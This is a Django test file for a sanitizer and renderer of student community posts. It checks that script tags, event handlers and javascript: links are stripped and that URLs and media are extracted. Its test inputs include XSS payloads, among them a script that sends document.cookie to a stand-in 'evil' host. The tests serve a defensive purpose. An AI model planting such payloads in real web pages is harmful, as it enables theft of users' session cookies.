"""Tests du moteur de rendu structurant pour posts et commentaires."""

from django.test import SimpleTestCase
from rest_framework.test import APITestCase

from .models import Etudiant, Post
from .render import render_entry, sanitize_text, extract_urls, extract_media


class SanitizeTextTests(SimpleTestCase):
    def test_script_tags_removed(self):
        self.assertNotIn("<script", sanitize_text("Salut <script>alert(1)</script> !"))
        self.assertIn("Salut", sanitize_text("Salut <script>alert(1)</script> !"))

    def test_event_handlers_removed(self):
        dirty = '<img src=x onerror="alert(1)">Bonjour'
        clean = sanitize_text(dirty)
        self.assertNotIn("onerror", clean)
        self.assertNotIn("<img", clean)

    def test_javascript_protocol_removed(self):
        self.assertNotIn(
            "javascript:",
            sanitize_text('Cliquez <a href="javascript:alert(1)">ici</a>'),
        )

    def test_encoded_html_is_decoded_then_cleaned(self):
        clean = sanitize_text("&lt;script&gt;alert(1)&lt;/script&gt;Texte")
        self.assertNotIn("script", clean)
        self.assertIn("Texte", clean)

    def test_line_breaks_preserved(self):
        self.assertEqual(sanitize_text("ligne 1\nligne 2"), "ligne 1\nligne 2")

    def test_none_returns_empty_string(self):
        self.assertEqual(sanitize_text(None), "")


class ExtractUrlsTests(SimpleTestCase):
    def test_extracts_safe_urls_in_order(self):
        urls = extract_urls("Voir https://exemple.com/a et http://test.org/b.")
        self.assertEqual(urls, ["https://exemple.com/a", "http://test.org/b"])

    def test_rejects_javascript_protocol(self):
        self.assertEqual(extract_urls("javascript:alert(1) https://ok.fr"), ["https://ok.fr"])

    def test_deduplicates(self):
        self.assertEqual(extract_urls("https://a.fr https://a.fr"), ["https://a.fr"])


class ExtractMediaTests(SimpleTestCase):
    def test_bbcode_image_extracted_and_removed_from_text(self):
        text, media = extract_media("Regarde [img]https://exemple.com/chat.jpg[/img] trop mignon")
        self.assertIn("trop mignon", text)
        self.assertNotIn("[img]", text)
        self.assertEqual(len(media), 1)
        self.assertEqual(media[0]["type"], "image")
        self.assertEqual(media[0]["url"], "https://exemple.com/chat.jpg")

    def test_media_description_attribute(self):
        _, media = extract_media(
            '[video description="Démo produit"]https://exemple.com/demo.mp4[/video]'
        )
        self.assertEqual(media[0]["type"], "video")
        self.assertEqual(media[0]["description"], "Démo produit")

    def test_bare_media_url_is_detected(self):
        _, media = extract_media("Voici le PDF https://exemple.com/cv.pdf")
        self.assertEqual(media[0]["type"], "file")


class RenderEntryTests(SimpleTestCase):
    def test_full_structure(self):
        result = render_entry("Alice", "2026-11-19T10:30:00Z", "Hello")
        self.assertEqual(
            set(result.keys()),
            {"auteur", "horodatage", "corps_du_message", "urls", "multimedia"},
        )
        self.assertEqual(result["auteur"], "Alice")
        self.assertEqual(result["corps_du_message"], "Hello")

    def test_malicious_content_is_neutralized(self):
        payload = (
            'Salut <script>fetch("http://evil/"+document.cookie)</script> '
            '<img src=x onerror="alert(1)"> '
            '<a href="javascript:alert(2)">lien</a> '
            'https://safe.example.com [img]https://exemple.com/a.png[/img]'
        )
        result = render_entry("Mallory", "2026-11-19T10:30:00Z", payload)

        body = result["corps_du_message"]
        self.assertNotIn("<script", body)
        self.assertNotIn("onerror", body)
        self.assertNotIn("javascript:", body)
        self.assertNotIn("[img]", body)
        self.assertIn("https://safe.example.com", result["urls"])
        self.assertEqual(result["multimedia"][0]["type"], "image")

    def test_pure_html_is_rejected_by_validator(self):
        from .validators import validate_community_content
        from rest_framework import serializers

        with self.assertRaises(serializers.ValidationError):
            validate_community_content("<script>alert(1)</script>")


class CommunityApiRenderTests(APITestCase):
    def test_posts_endpoint_exposes_clean_rendu(self):
        etudiant = Etudiant.objects.create(
            nom="Doe", prenom="Alice", email="alice@example.com",
            mot_de_passe="x", token="tok",
        )
        Post.objects.create(
            titre="Test",
            contenu="Salut <script>alert(1)</script> [img]https://exemple.com/a.png[/img]",
            auteur_etudiant=etudiant,
        )

        response = self.client.get("/api/posts/")
        self.assertEqual(response.status_code, 200)
        rendu = response.json()[0]["rendu"]

        self.assertEqual(rendu["auteur"], "Alice Doe")
        self.assertNotIn("<script", rendu["corps_du_message"])
        self.assertIn("Salut", rendu["corps_du_message"])
        self.assertEqual(rendu["multimedia"][0]["type"], "image")
        self.assertEqual(rendu["multimedia"][0]["url"], "https://exemple.com/a.png")
